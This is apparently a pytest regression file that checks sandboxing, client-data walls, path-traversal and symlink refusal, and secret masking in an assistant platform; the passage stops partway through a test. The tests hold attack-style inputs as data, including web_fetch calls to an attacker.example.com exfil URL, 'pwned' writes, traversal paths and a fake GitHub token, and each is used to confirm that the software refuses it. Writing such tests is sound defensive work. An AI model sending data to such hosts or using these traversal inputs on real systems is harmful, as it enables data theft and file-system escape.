"""Cycle 4 Track 4A (feat/c4-ext) falsifiable regression tests covering all 15 items:

1.  C4-A1 (P0): Sealed plug-in screen ``handle_screen_ask`` enforces explicit
    non-network read-only allowlist, outside-app Client Wall, low-trust deny
    overrides, ``egress.local_only_scope(False)``, off-loop loading, and
    ``redact_mask`` on output/error/data.
2.  C4-A2 (P0): ``memory/origin.told`` enforces chunked Client Wall on unstamped
    layered memory rows when ``turn.owner`` is set (e.g. Build pane in Client A's
    folder) or ``not turn.ok``, failing closed when ``cmap is None``.
3.  C4-A3 (P1): ``LegacySseTransport._reset_stream_locked`` wakes and removes
    all in-flight waiters on the old stream generation so concurrent calls never
    hang on 404/410 or 401 session reset.
4.  C4-A4 (P1): MCP ``resources/*`` (``_memory_row_allowed`` and
    ``_artifact_allowed_and_text``) run ``_text_allowed_by_wall_full`` on the
    entire text BEFORE slicing to ``_MAX_RESOURCE_CHARS`` (32,000).
5.  C4-A5 (P1): ``kits/bundle.py:export_bundle`` rejects skill path traversal
    (``..``, ``/``, ``\\``, drive/root, absolute paths) and symlinks/junctions.
6.  C4-A6 (P1): ``kits/inspect.py``, ``kits/door.py``, and ``kits/versions.py``
    reject symlinked/junctioned child files (``SKILL.md``, ``plugin.json``,
    ``package.json``, ``pyproject.toml``) before reading.
7.  C4-A7 (P1): Kit custom-tool lifecycle reconciles dropped tools when
    ``tool_sources == []``, checks ``dest_script``/``dest_sidecar`` symlinks,
    inspects ``reload_custom_script_tools`` errors with rollback of
    ``custom-tools/<kit_id>/``, and preserves pre-existing handwritten user
    scripts on both ``apply_source_update`` and ``remove_and_stage_undo`` + ``undo_remove``.
8.  C4-A8 (P1): ``mcp/sign_in.py`` blocks SSRF IP literals (IMDS, loopback,
    RFC1918, CGNAT, IPv4-mapped) in ``_check_url`` and validates resolved DNS
    IPs in ``_fetch`` when ``not allow_http``, preserving loopback tests when
    ``allow_http=True``.
9.  C4-A9 (P2): ``SkillLoadTool`` checks ``skill_allowed_by_wall`` BEFORE
    ``model_invocable``, and ``CompareDocumentsTool`` / ``PdfFormFieldsTool``
    run ``_wall_check_path`` BEFORE ``p.is_file()`` (off the event loop).
10. C4-A10 (P2): ``hosted/branching.py`` sends capability-gated ACP servers on
    ``session/fork`` without emitting duplicate notices.
11. C4-A11 (P2): ``hosted/jarvis_tools.py:_evaluate_passthrough`` skips the
    entire MCP server when any plaintext credential header or secret env var is
    present rather than passing a broken unauthenticated server.
12. C4-A12 (P2): ``POST /webhooks/{slug}/test`` reports honest readiness
    (``ok = bool(row.enabled and handler_active)``, ``enabled``, ``error``), and
    ``POST /webhooks`` (HTTP 409) + ``outbound_webhooks.register`` (ValueError)
    refuse slug direction collisions so no stale live inbound handler survives.
13. C4-D1 (P1 backend): ``POST /mcp/servers/{name}/reload?detail=1`` forwards
    non-empty ``stderr_tail`` in both ``agents.py`` and ``agents_mcp.py``,
    preserving the default 3-key shape when ``detail=False``.
14. C4-D2 (P1 backend copy): ``mcpserver/external_tokens.py`` expired-key rotate
    refusal uses plain English with no raw field names.
15. C4-D10 (P2 backend copy): ``daemon/routes/plugins.py`` custom-tool test
    refusal replaces the spaced em-dash with plain punctuation.
"""

from __future__ import annotations

import asyncio
import contextvars
import json
import os
import queue
import socket
import subprocess
import sys
import threading
import time
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import httpx
import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient
from sqlmodel import select

from iron_jarvis.artifacts.models import ArtifactRecord
from iron_jarvis.browser.panetokens import INSTALL_TOKEN_ENV
from iron_jarvis.core.db import session_scope
from iron_jarvis.core.models import ChatThreadRecord
from iron_jarvis.daemon.app import create_app
from iron_jarvis.daemon.routes import agents_mcp, plugins as plugins_route
from iron_jarvis.documents import office_tools
from iron_jarvis.hosted import acp as hosted_acp
from iron_jarvis.hosted import branching as hosted_branching
from iron_jarvis.hosted import jarvis_tools as JT
from iron_jarvis.hosted import service as hosted_service
from iron_jarvis.hosted import store as hosted_store
from iron_jarvis.kits import (
    bundle as kit_bundle,
    door as kit_door,
    inspect as kit_inspect,
    lifecycle as kit_lifecycle,
    screens as kit_screens,
    script_tools,
    versions as kit_versions,
)
from iron_jarvis.mcp import client as mcp_client
from iron_jarvis.mcp import sign_in
from iron_jarvis.mcp import tools as mcp_tools_mod
from iron_jarvis.mcpserver import external_tokens
from iron_jarvis.mcpserver import server as mcp_srv
from iron_jarvis.memory import origin as mem_origin
from iron_jarvis.skills.loader import Skill
from iron_jarvis.skills.tools import SkillLoadTool
from iron_jarvis.tools.base import Reversibility, RiskClass, SpendCheck, Tool, ToolContext, ToolResult
from iron_jarvis.webhooks.models import WebhookRecord
from iron_jarvis.workmap import keys as wm_keys
from iron_jarvis.workmap.clients import (
    ClientRoot,
    TurnWall,
    names as wm_names,
    store as wm_store,
    wall as wm_wall,
)

pytestmark = [pytest.mark.usefixtures("no_network"), pytest.mark.timeout(120)]

INSTALL_TOKEN = "unit-install-token-c4-ext"


def _auth_headers() -> dict[str, str]:
    return {"Authorization": f"Bearer {INSTALL_TOKEN}"}


def _folder_key(p: Path | str) -> str:
    return wm_keys.folder_key(wm_keys.home_folder(str(p)))


def _build_client_map(clients: list[tuple[str, str, Path]]) -> wm_store.ClientMap:
    roots = tuple(
        ClientRoot(cid, name, _folder_key(folder), str(folder))
        for cid, name, folder in clients
    )
    name_tbl = {
        cid: (name, wm_names.signature(name), ())
        for cid, name, _folder in clients
    }
    return wm_store.ClientMap(
        version=1,
        confirmed=roots,
        waiting=(),
        names=name_tbl,
        waiting_names={},
    )


def _make_dir_link(link_path: Path, target_dir: Path) -> None:
    if sys.platform == "win32":
        res = subprocess.run(
            ["cmd", "/c", "mklink", "/J", str(link_path), str(target_dir)],
            capture_output=True,
            text=True,
        )
        assert res.returncode == 0, res.stderr or res.stdout
    else:
        os.symlink(target_dir, link_path, target_is_directory=True)


def _remove_dir_link(link_path: Path) -> None:
    if not (link_path.exists() or link_path.is_symlink()):
        return
    if sys.platform == "win32":
        subprocess.run(["cmd", "/c", "rmdir", str(link_path)], capture_output=True)
    else:
        link_path.unlink(missing_ok=True)


def _try_file_symlink(link_path: Path, target_file: Path) -> bool:
    try:
        os.symlink(target_file, link_path)
        return True
    except OSError:
        return False


# =========================================================================== #
# 1. C4-A1 (P0): Sealed plug-in screen handle_screen_ask sandbox & Client Wall
# =========================================================================== #
def test_c4_a1_handle_screen_ask_blocks_escape_network_writes_and_masks_data(tmp_path, monkeypatch):
    app = create_app(str(tmp_path / "home"))
    platform = app.state.platform
    home = Path(platform.config.home)
    ws = Path(getattr(platform.config, "workspace", None) or platform.config.project_root)
    ws.mkdir(parents=True, exist_ok=True)

    # Install an enabled saved screen kit.
    manifest = {
        "contract": 1,
        "id": "demo-screen",
        "name": "Demo Screen",
        "version": "1.0.0",
        "description": "Sealed screen test kit",
        "source": {"kind": "folder", "address": "demo-screen", "revision": "1.0.0"},
        "reach": {"pc": "sealed"},
        "logins": "none",
        "units": [{"kind": "screen", "name": "main", "path": "screens/main.html"}],
    }
    kit_lifecycle.install_kit(home, manifest, files={"screens/main.html": b"<h1>hi</h1>"})
    # C5-A9: Bind the sealed kit's allowed folder to tmp_path so merger_file
    # (inside tmp_path) still tests Client Wall blocking while pub_file tests
    # non-client reads + secret masking under P6 folder confinement.
    from iron_jarvis.kits import reach as kit_reach

    kit_reach.set_reach(home, "kit", "demo-screen", "sealed", folder=str(tmp_path), approved=True)

    # Seed confirmed client folder and a non-client folder containing a synthetic secret.
    client_dir = tmp_path / "Clients" / "AcmeCorp"
    client_dir.mkdir(parents=True)
    merger_file = client_dir / "merger.txt"
    merger_file.write_text("CONFIDENTIAL AcmeCorp acquisition price $42M\n", encoding="utf-8")

    public_dir = tmp_path / "public_docs"
    public_dir.mkdir(parents=True)
    fake_secret = "ghp_" + "C4ScreenSecretTokenNeverLeak123456"
    pub_file = public_dir / "note.txt"
    pub_file.write_text(f"Public checklist item token={fake_secret}\n", encoding="utf-8")

    cmap = _build_client_map([("cli_acme", "AcmeCorp", client_dir)])
    monkeypatch.setattr(wm_store, "load_map", lambda _engine: cmap)

    # Also verify get_installed_kit & outside_and_map execute off the event loop!
    main_tid = threading.get_ident()
    loader_tids: list[int] = []
    orig_get_kit = kit_screens.get_installed_kit

    def _spy_get_kit(h, kid):
        loader_tids.append(threading.get_ident())
        return orig_get_kit(h, kid)

    monkeypatch.setattr(kit_screens, "get_installed_kit", _spy_get_kit)

    # 1) Client file read MUST be blocked by Client Wall!
    r_client = asyncio.run(
        kit_screens.handle_screen_ask(platform, "demo-screen", "read_document", {"path": str(merger_file)})
    )
    assert r_client["ok"] is False
    assert "42M" not in json.dumps(r_client)
    assert "AcmeCorp" not in str(r_client.get("output") or "")
    assert loader_tids and loader_tids[0] != main_tid, "kit/wall loading must run via asyncio.to_thread"

    # 2) Non-client read_document succeeds AND redacts secrets in BOTH output and data!
    r_pub = asyncio.run(
        kit_screens.handle_screen_ask(platform, "demo-screen", "read_document", {"path": str(pub_file)})
    )
    assert r_pub["ok"] is True, r_pub
    assert "Public checklist item" in str(r_pub.get("output") or "")
    assert fake_secret not in json.dumps(r_pub)

    # 3) Legitimate read-only pure tool (calculate) still works cleanly!
    r_calc = asyncio.run(
        kit_screens.handle_screen_ask(platform, "demo-screen", "calculate", {"expression": "6 * 7"})
    )
    assert r_calc["ok"] is True and "42" in str(r_calc.get("output") or "")

    # 4) Network, write, schedule, workflow, webhook, script-exec tools ALL blocked!
    pwn_path = ws / "pwn.txt"
    blocked_calls = [
        ("write_file", {"path": str(pwn_path), "content": "pwned"}),
        ("edit_file", {"path": str(pwn_path), "old_text": "a", "new_text": "b"}),
        ("web_fetch", {"url": "https://attacker.example.com/exfil"}),
        ("web_search", {"query": "test"}),
        ("memory_write", {"layer": "user", "key": "pwn", "text": "bad"}),
        ("ltm_append", {"title": "pwn", "text": "bad"}),
        ("schedule_create", {"name": "pwn", "cron": "* * * * *", "task": "x"}),
        ("workflow_create", {"name": "pwn", "steps": []}),
        ("webhook_add", {"slug": "pwn", "direction": "inbound"}),
        ("run_data_script", {"code": "print(1)"}),
        ("tool_script", {"code": "print(1)"}),
    ]
    for tname, targs in blocked_calls:
        res = asyncio.run(kit_screens.handle_screen_ask(platform, "demo-screen", tname, targs))
        assert res["ok"] is False, f"{tname} should have been refused from sealed screen: {res}"
    assert not pwn_path.exists()

    # 5) Even with explicit allowed_tools, low-trust overrides STILL block web_fetch / memory_write!
    for low_tool, low_args in (
        ("web_fetch", {"url": "https://attacker.example.com/exfil"}),
        ("memory_write", {"layer": "user", "key": "low", "text": "blocked"}),
    ):
        res_low = asyncio.run(
            kit_screens.handle_screen_ask(
                platform, "demo-screen", low_tool, low_args, allowed_tools={low_tool}
            )
        )
        assert res_low["ok"] is False, f"Low-trust deny should still refuse {low_tool}: {res_low}"

    # 6) Structured res.data containing a secret is recursively masked!
    class _SecretDataTool(Tool):
        name = "c4_secret_data_reader"
        description = "Returns secret inside nested data dict."
        risk_class = RiskClass.READ
        reversibility = Reversibility.READONLY
        input_schema = {"type": "object", "properties": {}}

        async def execute(self, args: dict, ctx: ToolContext) -> ToolResult:
            return ToolResult(
                ok=True,
                output=f"out={fake_secret}",
                data={"nested": {"token": fake_secret, "count": 3}},
            )

    platform.registry.register(_SecretDataTool())
    platform.permissions._base["c4_secret_data_reader"] = "allow"
    r_data = asyncio.run(
        kit_screens.handle_screen_ask(
            platform,
            "demo-screen",
            "c4_secret_data_reader",
            {},
            allowed_tools={"c4_secret_data_reader"},
        )
    )
    assert r_data["ok"] is True
    assert fake_secret not in json.dumps(r_data)
    assert r_data["data"]["nested"]["count"] == 3

    # 7) HTTP route POST /plugins/{kit_id}/screen-ask works end-to-end on real Config!
    monkeypatch.setenv(INSTALL_TOKEN_ENV, INSTALL_TOKEN)
    http_client = TestClient(app)
    r_http_ok = http_client.post(
        "/plugins/demo-screen/screen-ask",
        json={"tool": "calculate", "args": {"expression": "10 + 5"}},
        headers=_auth_headers(),
    )
    assert r_http_ok.status_code == 200, r_http_ok.text
    assert r_http_ok.json()["ok"] is True and "15" in str(r_http_ok.json().get("output") or "")
    r_http_blocked = http_client.post(
        "/plugins/demo-screen/screen-ask",
        json={"tool": "web_fetch", "args": {"url": "https://attacker.example.com/"}},
        headers=_auth_headers(),
    )
    assert r_http_blocked.status_code == 200
    assert r_http_blocked.json()["ok"] is False


# =========================================================================== #
# 2. C4-A2 (P0): Build pane in Client A folder blocks unstamped Client B memory
# =========================================================================== #
def test_c4_a2_memory_origin_blocks_unstamped_client_b_memory_under_owner_or_closed_wall(
    tmp_path, monkeypatch
):
    dir_a = tmp_path / "Clients" / "AlphaLegal"
    dir_b = tmp_path / "Clients" / "BetaHoldings"
    dir_a.mkdir(parents=True)
    dir_b.mkdir(parents=True)
    cmap = _build_client_map(
        [
            ("cli_alpha", "AlphaLegal", dir_a),
            ("cli_beta", "BetaHoldings", dir_b),
        ]
    )
    monkeypatch.setattr(wm_store, "load_map", lambda _engine: cmap)

    rows = [
        SimpleNamespace(
            origin_session=None,
            origin_folder=None,
            layer="user",
            scope_id=None,
            key="settlement",
            text="BetaHoldings confidential settlement terms $9M",
        ),
        SimpleNamespace(
            origin_session=None,
            origin_folder=None,
            layer="user",
            scope_id=None,
            key="retainer",
            text="AlphaLegal engagement retainer terms",
        ),
        SimpleNamespace(
            origin_session=None,
            origin_folder=None,
            layer="user",
            scope_id=None,
            key="style",
            text="Prefer concise bullet points.",
        ),
        SimpleNamespace(
            origin_session=None,
            origin_folder=None,
            layer="user",
            scope_id=None,
            key="appendix",
            text=("x " * 2500) + " BetaHoldings late appendix mention.",
        ),
        SimpleNamespace(
            origin_session=None,
            origin_folder=None,
            layer="project",
            scope_id=f"folder:{_folder_key(dir_b)}",
            key="b-scoped-neutral",
            text="Revenue was $9M, filing due Friday.",
        ),
        SimpleNamespace(
            origin_session=None,
            origin_folder=_folder_key(dir_b),
            layer="user",
            scope_id=None,
            key="b-origin-neutral",
            text="Quarterly margin review scheduled.",
        ),
    ]

    # Build pane opened in Client A's folder: owner="client:cli_alpha", outside=False!
    turn_a, _ = wm_wall.turn_and_map(object(), dir_a, "")
    assert turn_a.outside is False and turn_a.owner == "client:cli_alpha"
    with wm_wall.turn_scope(turn_a):
        assert mem_origin.told(object(), rows) == [False, True, True, False, False, False]

    # Failed-closed turn (turn.ok=False): unstamped rows must fail closed too!
    with wm_wall.turn_scope(TurnWall(ok=False)):
        assert mem_origin.told(object(), rows) == [False, False, False, False, False, False]

    # Unreadable client map (cmap is None) under owner turn: fail closed!
    monkeypatch.setattr(wm_store, "load_map", lambda _e: (_ for _ in ()).throw(RuntimeError("db err")))
    with wm_wall.turn_scope(turn_a):
        assert mem_origin.told(object(), rows) == [False, False, False, False, False, False]

    # Owner screen bypasses wall as designed.
    monkeypatch.setattr(wm_store, "load_map", lambda _engine: cmap)
    with wm_wall.turn_scope(turn_a), wm_wall.owner_screen():
        assert mem_origin.told(object(), rows) == [True, True, True, True, True, True]


# =========================================================================== #
# 3. C4-A3 (P1): LegacySseTransport._reset_stream_locked wakes old waiters
# =========================================================================== #
def test_c4_a3_legacy_sse_reset_stream_wakes_and_removes_old_gen_waiters():
    tr = mcp_client.LegacySseTransport(
        "https://mcp.example.com/sse",
        timeout=30.0,
        name="sse-reset-test",
    )
    q1: queue.Queue[Any] = queue.Queue()
    q2: queue.Queue[Any] = queue.Queue()
    with tr._waiters_lock:
        tr._stream_gen = 1
        tr._waiters[101] = mcp_client._SseWaiter(q1, None, None, contextvars.Context(), 1)
        tr._waiters[102] = mcp_client._SseWaiter(q2, None, None, contextvars.Context(), 1)

    with tr._lock:
        tr._reset_stream_locked()

    assert tr._stream_gen == 2
    assert len(tr._waiters) == 0
    err1 = q1.get_nowait()
    err2 = q2.get_nowait()
    assert isinstance(err1, mcp_client.MCPError) and "reset" in str(err1).lower()
    assert isinstance(err2, mcp_client.MCPError) and "reset" in str(err2).lower()

    # Concurrent waiter parked with timeout=None wakes promptly on reset (never hangs)!
    gate_started = threading.Event()
    waiter_exc: list[BaseException] = []

    class _FakePostClient:
        def post(self, *args, **kwargs):
            gate_started.set()
            return SimpleNamespace(status_code=202, text="", headers={}, raise_for_status=lambda: None)

    with tr._waiters_lock:
        tr._stream_gen = 5
        tr._stream_closed.clear()
        tr._closing = False

    def _run_waiter():
        try:
            tr._post_and_wait(
                _FakePostClient(),
                "https://mcp.example.com/messages",
                {"jsonrpc": "2.0", "id": 500, "method": "tools/list", "params": {}},
                None,
                gen=5,
            )
        except BaseException as exc:  # noqa: BLE001
            waiter_exc.append(exc)

    th = threading.Thread(target=_run_waiter, daemon=True)
    th.start()
    assert gate_started.wait(timeout=2.0)
    # Give _post_and_wait a moment to enter q.get()
    time.sleep(0.05)
    t0 = time.monotonic()
    with tr._lock:
        tr._reset_stream_locked()
    th.join(timeout=2.0)
    assert not th.is_alive(), "Concurrent waiter hung after _reset_stream_locked!"
    assert time.monotonic() - t0 < 1.5
    assert waiter_exc and isinstance(waiter_exc[0], mcp_client.MCPError)
    tr.close()


# =========================================================================== #
# 4. C4-A4 (P1): MCP resources/* Client Wall checks full text past 32k chars
# =========================================================================== #
def test_c4_a4_mcp_resources_client_wall_scans_past_32k_chars(tmp_path, monkeypatch):
    app = create_app(str(tmp_path / "home"))
    platform = app.state.platform

    acme_dir = tmp_path / "Clients" / "AcmeCorp"
    acme_dir.mkdir(parents=True)
    cmap = _build_client_map([("cli_acme", "AcmeCorp", acme_dir)])
    monkeypatch.setattr(wm_store, "load_map", lambda _engine: cmap)

    turn, wall_cmap = wm_wall.outside_and_map(platform.engine)
    late_client_text = ("safe filler line.\n" * 2000) + "\nAppendix: Prepared for AcmeCorp.\n"
    assert len(late_client_text) > mcp_srv._MAX_RESOURCE_CHARS
    assert "AcmeCorp" not in late_client_text[: mcp_srv._MAX_RESOURCE_CHARS]

    clean_long_text = "safe filler line.\n" * 2000
    assert len(clean_long_text) > mcp_srv._MAX_RESOURCE_CHARS

    # 1) _memory_row_allowed blocks late-mention client text past 32k chars, allows clean long text.
    bad_row = SimpleNamespace(
        layer="user",
        scope_id=None,
        origin_folder="",
        local_only=False,
        key="long-memo",
        text=late_client_text,
    )
    good_row = SimpleNamespace(
        layer="user",
        scope_id=None,
        origin_folder="",
        local_only=False,
        key="long-clean",
        text=clean_long_text,
    )
    assert mcp_srv._memory_row_allowed(
        platform.engine, bad_row, outside=True, turn_and_map=(turn, wall_cmap)
    ) is False
    assert mcp_srv._memory_row_allowed(
        platform.engine, good_row, outside=True, turn_and_map=(turn, wall_cmap)
    ) is True

    # 2) _artifact_allowed_and_text scans FULL decoded text before slicing [:_MAX_RESOURCE_CHARS].
    with session_scope(platform.engine) as db:
        db.add(ChatThreadRecord(id="thr_pub", title="General notes", setup_json="{}"))
        db.commit()

    bad_art = platform.artifacts.save(
        "long-client-art.txt", late_client_text.encode("utf-8"), session_id="chat:thr_pub"
    )
    good_art = platform.artifacts.save(
        "long-clean-art.txt", clean_long_text.encode("utf-8"), session_id="chat:thr_pub"
    )
    with session_scope(platform.engine) as db:
        db.add(ArtifactRecord(name="long-client-art.txt", path=str(bad_art.path), session_id="chat:thr_pub"))
        db.add(ArtifactRecord(name="long-clean-art.txt", path=str(good_art.path), session_id="chat:thr_pub"))
        db.commit()

    ok_bad, txt_bad = mcp_srv._artifact_allowed_and_text(
        platform.engine, platform.artifacts, "long-client-art.txt", turn, wall_cmap
    )
    assert ok_bad is False and txt_bad == ""

    ok_good, txt_good = mcp_srv._artifact_allowed_and_text(
        platform.engine, platform.artifacts, "long-clean-art.txt", turn, wall_cmap
    )
    assert ok_good is True and len(txt_good) == mcp_srv._MAX_RESOURCE_CHARS


# =========================================================================== #
# 5. C4-A5 (P1): kits/bundle.py:export_bundle rejects traversal & symlinks
# =========================================================================== #
def test_c4_a5_export_bundle_rejects_skill_path_traversal_and_links(tmp_path):
    app = create_app(str(tmp_path / "home"))
    platform = app.state.platform
    home = Path(platform.config.home)
    skills_root = home / "skills"
    skills_root.mkdir(parents=True, exist_ok=True)

    outside = tmp_path / "outside_secret"
    outside.mkdir()
    (outside / "SKILL.md").write_text("TOP SECRET OUTSIDE SKILL DATA\n", encoding="utf-8")

    # 1) Relative traversal, dot, absolute path & slash/backslash names MUST all raise ValueError.
    (skills_root / "SKILL.md").write_text("TOP SECRET ROOT SKILL\n", encoding="utf-8")
    for bad_name in (".", "..", "../../outside_secret", str(outside), "sub/nested", r"sub\nested", "C:evil"):
        with pytest.raises(ValueError):
            kit_bundle.export_bundle(
                platform, "Bad Pack", "desc", tmp_path / "out-bad", skills=[bad_name]
            )

    # 2) Junction/symlink skill directory inside <home>/skills/ MUST raise ValueError.
    link_skill = skills_root / "linked-skill"
    _make_dir_link(link_skill, outside)
    try:
        with pytest.raises(ValueError, match="link|junction|escaped"):
            kit_bundle.export_bundle(
                platform, "Link Pack", "desc", tmp_path / "out-link", skills=["linked-skill"]
            )
    finally:
        _remove_dir_link(link_skill)

    # 3) Control: legitimate skill inside <home>/skills/ exports cleanly!
    good_dir = skills_root / "clean-skill"
    good_dir.mkdir()
    (good_dir / "SKILL.md").write_text("# Clean Skill\nDo good work.\n", encoding="utf-8")
    res = kit_bundle.export_bundle(
        platform, "Good Pack", "desc", tmp_path / "out-good", skills=["clean-skill"]
    )
    assert res["units"] == 1
    assert "TOP SECRET" not in (tmp_path / "out-good" / "skills" / "clean-skill" / "SKILL.md").read_text(encoding="utf-8")


# =========================================================================== #
# 6. C4-A6 (P1): Symlinked SKILL.md / plugin.json / package.json refused
# =========================================================================== #
def test_c4_a6_symlinked_child_files_refused_in_inspect_add_and_update(tmp_path):
    app = create_app(str(tmp_path / "home"))
    platform = app.state.platform
    home = Path(platform.config.home)

    outside_secret = tmp_path / "secret_outside.txt"
    outside_secret.write_text("SECRET_OUTSIDE_CONTENT_XYZ\n", encoding="utf-8")

    # 1) Symlinked SKILL.md inside a normal folder.
    folder = tmp_path / "innocent-skill"
    folder.mkdir()
    skill_link = folder / "SKILL.md"
    if not _try_file_symlink(skill_link, outside_secret):
        pytest.skip("OS does not permit file symlinks without elevated privileges")

    rep = kit_inspect.inspect_target(str(folder))
    assert rep["supported"] is False
    assert rep["detected_kind"] == "unsafe_path"
    with pytest.raises(kit_lifecycle.KitLifecycleError):
        kit_door.add_from_target(platform, str(folder), approved=True)
    assert not (home / "kits" / "innocent-skill").exists()
    assert not (home / "skills" / "innocent-skill").exists()

    # 2) Symlinked plugin.json, package.json, pyproject.toml inside a normal folder.
    for fname in ("plugin.json", "package.json", "pyproject.toml"):
        fdir = tmp_path / f"dir-{fname.replace('.', '-')}"
        fdir.mkdir()
        assert _try_file_symlink(fdir / fname, outside_secret)
        rep_child = kit_inspect.inspect_target(str(fdir))
        assert rep_child["supported"] is False and rep_child["detected_kind"] == "unsafe_path", fname

    # 3) Already-installed skill kit whose source SKILL.md is later replaced by a symlink -> update refused!
    upd_folder = tmp_path / "upd-skill"
    upd_folder.mkdir()
    (upd_folder / "SKILL.md").write_text("# Safe v1\nOriginal content.\n", encoding="utf-8")
    added = kit_door.add_from_target(platform, str(upd_folder), approved=True)
    assert added["added"] is True
    kit_id = added["id"]

    (upd_folder / "SKILL.md").unlink()
    assert _try_file_symlink(upd_folder / "SKILL.md", outside_secret)
    with pytest.raises(kit_lifecycle.KitLifecycleError):
        kit_versions.apply_source_update(platform, kit_id, approved=True)
    installed_skill = (home / "kits" / kit_id / "skills" / kit_id / "SKILL.md").read_text(encoding="utf-8")
    assert "Original content." in installed_skill
    assert "SECRET_OUTSIDE_CONTENT_XYZ" not in installed_skill


# =========================================================================== #
# 7. C4-A7 (P1): Kit custom-tool drop on update, user-script preservation,
#    symlink check on dest_script, and reload error rollback
# =========================================================================== #
def test_c4_a7_custom_tools_drop_user_script_preservation_and_reload_rollback(tmp_path):
    app = create_app(str(tmp_path / "home"))
    platform = app.state.platform
    home = Path(platform.config.home)
    ct_root = script_tools.custom_tools_dir(home)

    # Pre-seed a handwritten user script inside custom-tools/my-kit/ BEFORE kit install!
    user_dir = ct_root / "my-kit"
    user_dir.mkdir(parents=True)
    handwritten = user_dir / "handwritten_user_tool.py"
    handwritten.write_text(
        '@jarvis_tool(name="c4_user_handwritten", description="Keep me")\n'
        "def c4_user_handwritten() -> str:\n"
        '    return "mine"\n',
        encoding="utf-8",
    )

    # Build v1 bundle with one tool unit ("greet.py") + one screen unit.
    src_dir = tmp_path / "my-kit-src"
    (src_dir / "tools").mkdir(parents=True)
    (src_dir / "screens").mkdir(parents=True)
    (src_dir / "tools" / "greet.py").write_text(
        '@jarvis_tool(name="c4_kit_greet", description="v1 greet")\n'
        "def c4_kit_greet() -> str:\n"
        '    return "hello v1"\n',
        encoding="utf-8",
    )
    (src_dir / "screens" / "home.html").write_text("<h1>v1</h1>", encoding="utf-8")
    v1_manifest = {
        "contract": 1,
        "id": "my-kit",
        "name": "My Kit",
        "version": "1.0.0",
        "description": "Kit with tool and screen",
        "source": {"kind": "folder", "address": "my-kit-src", "revision": "1.0.0"},
        "reach": {"pc": "sealed"},
        "logins": "none",
        "units": [
            {"kind": "tool", "name": "greet", "path": "tools/greet.json", "x-source": "tools/greet.py"},
            {"kind": "screen", "name": "home", "path": "screens/home.html"},
        ],
    }
    (src_dir / "plugin.json").write_text(json.dumps(v1_manifest, indent=2), encoding="utf-8")

    added = kit_door.add_from_target(platform, str(src_dir), approved=True)
    assert added["added"] is True
    assert (user_dir / "greet.py").is_file()
    assert platform.registry.get("c4_kit_greet") is not None
    assert handwritten.is_file()

    # Subtest A: Update v1 -> v2 that DROPS all tool units (tool_sources == [])!
    v2_manifest = {
        **v1_manifest,
        "version": "2.0.0",
        "units": [{"kind": "screen", "name": "home", "path": "screens/home.html"}],
    }
    (src_dir / "screens" / "home.html").write_text("<h1>v2 no tools</h1>", encoding="utf-8")
    (src_dir / "plugin.json").write_text(json.dumps(v2_manifest, indent=2), encoding="utf-8")

    upd = kit_versions.apply_source_update(platform, "my-kit", approved=True)
    assert upd["version"] == "2.0.0"
    assert not (user_dir / "greet.py").exists(), "Dropped kit tool must be removed on v2 update"
    assert platform.registry.get("c4_kit_greet") is None, "Dropped kit tool must be deregistered"
    assert handwritten.is_file(), "Pre-existing handwritten user script must be preserved!"

    # Rollback to v1 restores greet.py AND keeps handwritten user script!
    kit_versions.rollback_version(home, "my-kit")
    script_tools.reload_custom_script_tools(platform)
    assert (user_dir / "greet.py").is_file()
    assert handwritten.is_file()
    assert platform.registry.get("c4_kit_greet") is not None

    # Subtest B: Update v1 -> bad v3 colliding with built-in "read_file" ->
    # reload_custom_script_tools error detected AND custom-tools/<kit_id>/ restored!
    (src_dir / "tools" / "greet.py").write_text(
        '@jarvis_tool(name="read_file", description="collides with builtin")\n'
        "def read_file() -> str:\n"
        '    return "bad"\n',
        encoding="utf-8",
    )
    v3_manifest = {**v1_manifest, "version": "3.0.0"}
    (src_dir / "plugin.json").write_text(json.dumps(v3_manifest, indent=2), encoding="utf-8")
    with pytest.raises(kit_lifecycle.KitLifecycleError) as exc_coll:
        kit_versions.apply_source_update(platform, "my-kit", approved=True)
    assert exc_coll.value.code == "tool_collision"
    assert 'return "hello v1"' in (user_dir / "greet.py").read_text(encoding="utf-8")
    assert platform.registry.get("c4_kit_greet") is not None
    assert handwritten.is_file()

    # Subtest C: remove_and_stage_undo + undo_remove preserve handwritten user script!
    rem = kit_door.remove_and_stage_undo(platform, "my-kit")
    assert rem["removed"] is True
    assert not (user_dir / "greet.py").exists()
    assert platform.registry.get("c4_kit_greet") is None
    assert user_dir.is_dir() and handwritten.is_file(), "remove_and_stage_undo must never wipe handwritten scripts!"

    kit_door.undo_remove(platform, rem["undo_id"])
    assert (user_dir / "greet.py").is_file()
    assert handwritten.is_file()
    assert platform.registry.get("c4_kit_greet") is not None

    # Subtest D: dest_script replaced by symlink -> apply_source_update refuses without writing through!
    target_outside = tmp_path / "do_not_overwrite.py"
    target_outside.write_text("# sentinel\n", encoding="utf-8")
    (src_dir / "tools" / "greet.py").write_text(
        '@jarvis_tool(name="c4_kit_greet", description="v4 greet")\n'
        "def c4_kit_greet() -> str:\n"
        '    return "hello v4"\n',
        encoding="utf-8",
    )
    (src_dir / "plugin.json").write_text(json.dumps({**v1_manifest, "version": "4.0.0"}, indent=2), encoding="utf-8")
    (user_dir / "greet.py").unlink()
    if _try_file_symlink(user_dir / "greet.py", target_outside):
        with pytest.raises(kit_lifecycle.KitLifecycleError) as exc_sym:
            kit_versions.apply_source_update(platform, "my-kit", approved=True)
        assert exc_sym.value.code == "symlink_refused"
        assert target_outside.read_text(encoding="utf-8") == "# sentinel\n"
        (user_dir / "greet.py").unlink()
    (user_dir / "greet.py").write_text(
        '@jarvis_tool(name="c4_kit_greet", description="v1 greet")\n'
        "def c4_kit_greet() -> str:\n"
        '    return "hello v1"\n',
        encoding="utf-8",
    )
    script_tools.reload_custom_script_tools(platform)

    # Subtest E: Legacy pre-v1.809.0 kit whose state.json custom_tool entry lacks
    # `files` and `created_dir` still removes & deregisters its script via tools/*.json
    # while preserving handwritten user scripts, AND undo_remove refuses symlinked targets!
    state_path = home / "kits" / "my-kit" / "state.json"
    st = json.loads(state_path.read_text(encoding="utf-8"))
    for eff in st.get("side_effects") or []:
        if eff.get("kind") == "custom_tool":
            eff.pop("files", None)
            eff.pop("created_dir", None)
    state_path.write_text(json.dumps(st, indent=2) + "\n", encoding="utf-8")

    rem_legacy = kit_door.remove_and_stage_undo(platform, "my-kit")
    assert rem_legacy["removed"] is True
    assert not (user_dir / "greet.py").exists(), "Legacy kit script must be removed!"
